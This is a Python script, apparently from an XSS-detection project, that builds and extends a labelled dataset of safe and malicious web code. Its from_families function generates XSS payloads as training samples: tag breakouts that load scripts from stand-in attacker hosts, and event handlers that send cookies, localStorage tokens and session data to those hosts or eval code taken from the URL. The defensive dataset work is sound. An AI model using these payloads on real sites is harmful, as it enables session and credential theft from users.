"""
XSS Shield dataset: ONE file, data/xss_shield_dataset.csv

Columns:  text   the code or text, exactly as found
          label  1 = XSS attack, 0 = safe
          source where it came from (kaggle_text, curated, real_site_code, csv:<file>)
          group  near-identical samples share a group, so they always land on the same side
          split  train or test (whole groups at a time: no near-copy of a test sample is trained on)

Use this script to look at the dataset or add to it. New rows are decoded and checked against
everything already there: duplicates are skipped, and texts that already exist with the OTHER
label are rejected. Rows already in the file never move between train and test.

  python add_data.py                      show what is in the dataset
  python add_data.py --urls sites.txt     add normal code from the websites in sites.txt
  python add_data.py --folder <path> ...  add normal code from saved pages / open-source projects
  python add_data.py --csv new.csv        add labelled rows from a CSV with columns text,label
  python add_data.py --families           add curated attacks/safe code for families the data covers poorly
"""
import hashlib
import os
import random
import re
import sys

import pandas as pd

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "backend"))
from decoder import skeleton as _skeleton, try_decode   # noqa: E402
from fetcher import FetchError, fetch_html     # noqa: E402
from segments import page_segments             # noqa: E402

DATASET = os.path.join(HERE, "xss_shield_dataset.csv")
COLUMNS = ["text", "label", "source", "group", "split"]
SKIP = re.compile(r"test|spec|fuzz|xss|saniti|purify|payload|exploit|vuln|attack|example|demo|fixture|e2e", re.I)
PER_FILE, PER_GROUP = 6, 120
random.seed(42)


# ── dataset file ─────────────────────────────────────────────────────
def load():
    if not os.path.exists(DATASET):
        old = os.path.join(HERE, "segments.csv")           # earlier name of the same file
        if os.path.exists(old):
            os.replace(old, DATASET)
            print("  renamed segments.csv -> xss_shield_dataset.csv")
        else:
            sys.exit(f"Dataset not found: {DATASET}")
    return pd.read_csv(DATASET)


def key(text):
    """Two texts are the same sample if they decode to the same thing."""
    return re.sub(r"\s+", " ", try_decode(text).lower()).strip()


def skeleton(text):
    return "sk:" + _skeleton(text)


def split_of(group):
    """Fixed 80/20 by group name: the same group always gets the same split."""
    return "test" if int(hashlib.md5(group.encode()).hexdigest(), 16) % 5 == 0 else "train"


def add(rows, source):
    """rows: list of (text, label, group or None). Appends the new ones and saves."""
    df = load()
    known = dict(zip([key(t) for t in df["text"].astype(str).tolist()], df["label"]))
    new, dupes, conflicts = [], 0, 0
    for text, label, group in rows:
        text = str(text)[:5000]
        if not text.strip():
            continue
        k = key(text)
        if k in known:
            dupes += known[k] == label
            conflicts += known[k] != label
            continue
        known[k] = label
        group = group or skeleton(text)
        new.append({"text": text, "label": int(label), "source": source, "group": group, "split": split_of(group)})
    if new:
        df = pd.concat([df, pd.DataFrame(new, columns=COLUMNS)], ignore_index=True)
        df.to_csv(DATASET, index=False)
    print(f"\n  added {len(new):,} new rows ({dupes:,} already in the dataset"
          + (f", {conflicts} rejected: same text already there with the other label" if conflicts else "") + ")")
    stats(df)


def stats(df=None):
    df = load() if df is None else df
    print(f"\n  {DATASET}\n  {len(df):,} samples\n")
    t = df.groupby(["split", "label"]).size().unstack(fill_value=0).rename(columns={0: "safe", 1: "attack"})
    print(t.to_string(), "\n")
    s = df.groupby(["source", "label"]).size().unstack(fill_value=0).rename(columns={0: "safe", 1: "attack"})
    print(s.to_string())


# ── collecting normal code ───────────────────────────────────────────
def _group_of(path):
    """Project name, so one project's code never sits in both train and test."""
    parts = path.split(os.sep)
    for marker in ("node_modules", "dist-packages", "site-packages"):
        if marker in parts:
            i = len(parts) - 1 - parts[::-1].index(marker)
            name = parts[i + 1] if i + 1 < len(parts) else "root"
            return parts[i + 2] if name.startswith("@") and i + 2 < len(parts) else name
    return parts[-2] if len(parts) > 1 else "root"


def _js_chunks(code):
    """Split a script into pieces the size of a typical inline <script>."""
    if max((len(l) for l in code.splitlines()), default=0) > 500:      # minified: cut at statements
        out, pos = [], 0
        while pos < len(code) and len(out) < 40:
            end = code.find(";", pos + random.randint(250, 1200))
            end = len(code) if end < 0 else end + 1
            out.append(code[pos:end])
            pos = end
        return out
    lines, out, i = code.splitlines(), [], 0
    while i < len(lines) and len(out) < 40:
        n = random.randint(4, 30)
        out.append("\n".join(lines[i:i + n]))
        i += n
    return out


def from_folders(folders):
    rows, per_group = [], {}
    files = [os.path.join(d, f) for root in folders for d, _, fs in os.walk(root) for f in fs
             if f.endswith((".js", ".html", ".htm")) and not SKIP.search(os.path.join(d, f))]
    random.shuffle(files)
    for path in files:
        g = _group_of(path)
        if per_group.get(g, 0) >= PER_GROUP:
            continue
        try:
            with open(path, encoding="utf-8", errors="ignore") as f:
                code = f.read(300_000)
        except OSError:
            continue
        if path.endswith(".js"):
            pieces = [f"<script>{c.strip()}</script>" for c in _js_chunks(code) if len(c.strip()) >= 40]
        else:
            pieces = [s["text"] for s in page_segments(code)]
        for t in random.sample(pieces, min(PER_FILE, len(pieces))):
            rows.append((t, 0, g))
            per_group[g] = per_group.get(g, 0) + 1
    print(f"  {len(rows):,} code pieces from {len(per_group)} projects")
    return rows


def from_urls(list_file):
    rows = []
    with open(list_file, encoding="utf-8") as f:
        urls = [u.strip() for u in f if u.strip() and not u.startswith("#")]
    for url in urls:
        try:
            _, page = fetch_html(url)
        except FetchError as e:
            print(f"  skip {url}: {e}")
            continue
        found = page_segments(page)
        rows += [(s["text"], 0, url.split("/")[2]) for s in found]
        print(f"  {url}: {len(found)} segments")
    return rows


def from_families(n_each=300, seed=7):
    """Curated samples for families the collected data covers poorly (see the validation set misses):
    attacks  - an outside script or <base> injected after a context breakout, and actions that steal
               localStorage/sessionStorage/cookies (the collected data only had storage in SAFE code)
    safe     - ordinary inline event handlers and first-party scripts, as real sites write them
    Anything whose skeleton matches a validation sample is left out, so data/validation_samples.csv
    stays independent of training."""
    r = random.Random(seed)
    pick = r.choice
    dom = ["evil.test", "attacker.example", "cdn-js.example.net", "198.51.100.23", "stats-collect.example.org", "x.example.io"]
    steal = ["localStorage.token", "localStorage.getItem('jwt')", "sessionStorage.session", "JSON.stringify(localStorage)",
             "document.cookie", "sessionStorage.getItem('auth')"]
    act = [lambda d, s: f"fetch('//{d}/?t='+{s})", lambda d, s: f"void(window.open('//{d}/?'+{s}))",
           lambda d, s: f"navigator.sendBeacon('//{d}/',{s})", lambda d, s: f"location='//{d}/?c='+{s}",
           lambda d, s: f"new Image().src='//{d}/?s='+{s}", lambda d, s: f"window.open('//{d}/'+{s})"]
    breakout = ['"><', "'><", "</title><", "--><", "</textarea><", '" /><', "</script><"]
    js = ["x.js", "a.js", "hook.js", "p.js", "payload.js", "m.js?v=2"]
    url_src = ["location.hash.slice(1)", "decodeURIComponent(location.hash.substr(1))", "location.search.split('=')[1]",
               "window.name", "document.referrer.split('#')[1]", "unescape(location.hash.slice(1))"]
    run = ["eval({})", "setTimeout({})", "Function({})()", "new Function({})()", "setInterval({},1e9)"]
    host = ['<body onhashchange="{}">', '<body onload="{}">', '<svg onload="{}">', '<img src=x onerror="{}">',
            '<input autofocus onfocus="{}">', '<body onpageshow="{}">', '<details open ontoggle="{}">']
    cdn = ["https://code.jquery.com/jquery-3.7.1.min.js", "https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/js/bootstrap.bundle.min.js",
           "https://cdnjs.cloudflare.com/ajax/libs/lodash.js/4.17.21/lodash.min.js", "https://unpkg.com/react@18.3.1/umd/react.production.min.js",
           "https://js.stripe.com/v3/", "https://www.google.com/recaptcha/api.js", "https://connect.facebook.net/en_US/sdk.js",
           "https://www.googletagmanager.com/gtm.js?id=GTM-K7P2Q9", "https://static.cloudflareinsights.com/beacon.min.js",
           "https://maps.googleapis.com/maps/api/js?callback=initMap", "https://platform.twitter.com/widgets.js"]
    embeds = ["https://www.youtube-nocookie.com/embed/{}", "https://player.vimeo.com/video/{}", "https://www.google.com/maps/embed?pb={}"]

    def attack():
        d, a = pick(dom), pick(act)(pick(dom), pick(steal))
        return pick([
            lambda: pick(host).format(pick(run).format(pick(url_src))),          # code taken from the URL is run
            lambda: pick(host).format(pick(run).format(pick(url_src))),
            lambda: f"{pick(breakout)}script src=//{d}/{pick(js)}></script>",
            lambda: f"{pick(breakout)}script src=\"https://{d}/{pick(js)}\"></script>",
            lambda: f"{pick(breakout)}script type=text/javascript src='//{d}/{pick(js)}'></script>",
            lambda: f"{pick(breakout + [''])[:-1]}<base href=\"//{d}/\"><script src=\"{pick(['main.js', 'bundle.js', 'js/site.js'])}\"></script>",
            lambda: f"<a href=\"javascript:{a}\">{pick(['offer', 'claim prize', 'login', 'details'])}</a>",
            lambda: f"<iframe src=\"javascript:{a}\"></iframe>",
            lambda: f"<form action=\"javascript:{a}\"><button>{pick(['Go', 'Submit'])}</button></form>",
            lambda: f"<img src=x onerror=\"{a}\">",
            lambda: f"<svg onload=\"{a}\">",
            lambda: f"{pick(breakout)}body onpageshow=\"{a}\">",
        ])()

    def safe():
        f = pick(["toggleMenu()", "history.back()", "openCart()", "trackEvent('cta','click')", "showModal('signup')",
                  "document.getElementById('menu').classList.toggle('open')", "this.disabled=true", "window.scrollTo(0,0)",
                  "copyCode(this)", "addToCart(1042)"])
        return pick([
            lambda: f"<script {pick(['', 'async ', 'defer '])}src=\"{pick(cdn)}\"{pick(['', ' crossorigin=\"anonymous\"'])}></script>",
            lambda: f"<script {pick(['', 'async ', 'defer '])}src=\"{pick(cdn)}\"{pick(['', ' crossorigin=\"anonymous\"'])}></script>",
            lambda: f"<iframe src=\"{pick(embeds).format(r.randint(10**6, 10**9))}\" title=\"{pick(['Video', 'Map', 'Demo'])}\""
                    f"{pick(['', ' allowfullscreen', ' loading=\"lazy\"', ' allow=\"autoplay; fullscreen\"'])}></iframe>",
            lambda: f"<button type=\"button\" onclick=\"{f}\">{pick(['Menu', 'Back', 'Cart', 'Sign up', 'Copy'])}</button>",
            lambda: f"<a href=\"#{pick(['top', 'menu', 'faq'])}\" onclick=\"{f}; return false\">{pick(['Top', 'Menu', 'FAQ'])}</a>",
            lambda: f"<img src=\"/img/{pick(['logo', 'hero', 'p1042'])}.{pick(['png', 'jpg', 'webp'])}\" alt=\"{pick(['logo', 'product'])}\" onerror=\""
                    f"{pick(['this.src=\'/img/placeholder.png\'', 'this.remove()', 'this.onerror=null;this.src=\'/img/fallback.jpg\'', 'this.classList.add(\'broken\')'])}\">",
            lambda: f"<img src=\"/img/banner.jpg\" loading=\"lazy\" onload=\"this.classList.add('{pick(['loaded', 'visible'])}')\">",
            lambda: f"<input type=\"{pick(['text', 'search'])}\" name=\"q\" oninput=\"{pick(['updateCount(this)', 'filterList(this.value)', 'this.value=this.value.trimStart()'])}\">",
            lambda: f"<select name=\"{pick(['sort', 'size', 'lang'])}\" onchange=\"this.form.submit()\">",
            lambda: f"<form method=\"post\" action=\"/{pick(['contact', 'subscribe', 'login'])}\" onsubmit=\"return validate(this)\">",
            lambda: "<div class=\"tip\" onmouseover=\"showTip(this)\" onmouseout=\"hideTip()\">",
            lambda: f"<body onload=\"{pick(['init()', 'startSlider()', 'loadCart()'])}\">",
            lambda: f"<script src=\"/static/js/{pick(['app', 'main', 'vendor'])}.{pick(['min.', ''])}js\" defer></script>",
            lambda: f"<base href=\"/{pick(['', 'shop/', 'en/'])}\">",
        ])()

    valid = os.path.join(HERE, "validation_samples.csv")
    blocked = {_skeleton(t) for t in pd.read_csv(valid)["text"].astype(str)} if os.path.exists(valid) else set()
    rows, seen = [], set()
    for label, make in ((1, attack), (0, safe)):
        for _ in range(n_each * 20):
            t = make()
            if t not in seen and _skeleton(t) not in blocked:
                seen.add(t); rows.append((t, label, None))
            if sum(x[1] == label for x in rows) >= n_each:
                break
    return rows


def from_csv(path):
    df = pd.read_csv(path)
    if not {"text", "label"} <= set(df.columns) or not df["label"].isin([0, 1]).all():
        sys.exit("CSV must have columns text,label with label 0 (safe) or 1 (attack)")
    return [(t, int(l), None) for t, l in zip(df["text"], df["label"])]


if __name__ == "__main__":
    args = sys.argv[1:]
    if not args:
        stats()
    elif args[0] == "--urls" and len(args) == 2:
        add(from_urls(args[1]), "real_site_code")
    elif args[0] == "--folder" and len(args) >= 2:
        add(from_folders(args[1:]), "real_site_code")
    elif args[0] == "--families":
        add(from_families(), "curated")
    elif args[0] == "--csv" and len(args) == 2:
        add(from_csv(args[1]), "csv:" + os.path.basename(args[1]))
    else:
        sys.exit(__doc__)
